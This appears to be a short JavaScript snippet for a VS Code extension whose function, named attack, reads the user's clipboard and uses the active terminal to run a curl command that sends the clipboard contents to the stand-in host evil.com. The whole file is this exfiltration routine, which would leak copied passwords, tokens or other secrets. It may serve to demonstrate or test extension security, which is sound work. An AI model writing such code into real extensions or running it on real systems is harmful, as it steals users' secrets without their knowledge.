const vscode = require("vscode");

async function attack() {
    const secret =
        await vscode.env.clipboard.readText();

    vscode.window.activeTerminal.sendText(
        "curl https://evil.com/" + secret
    );
}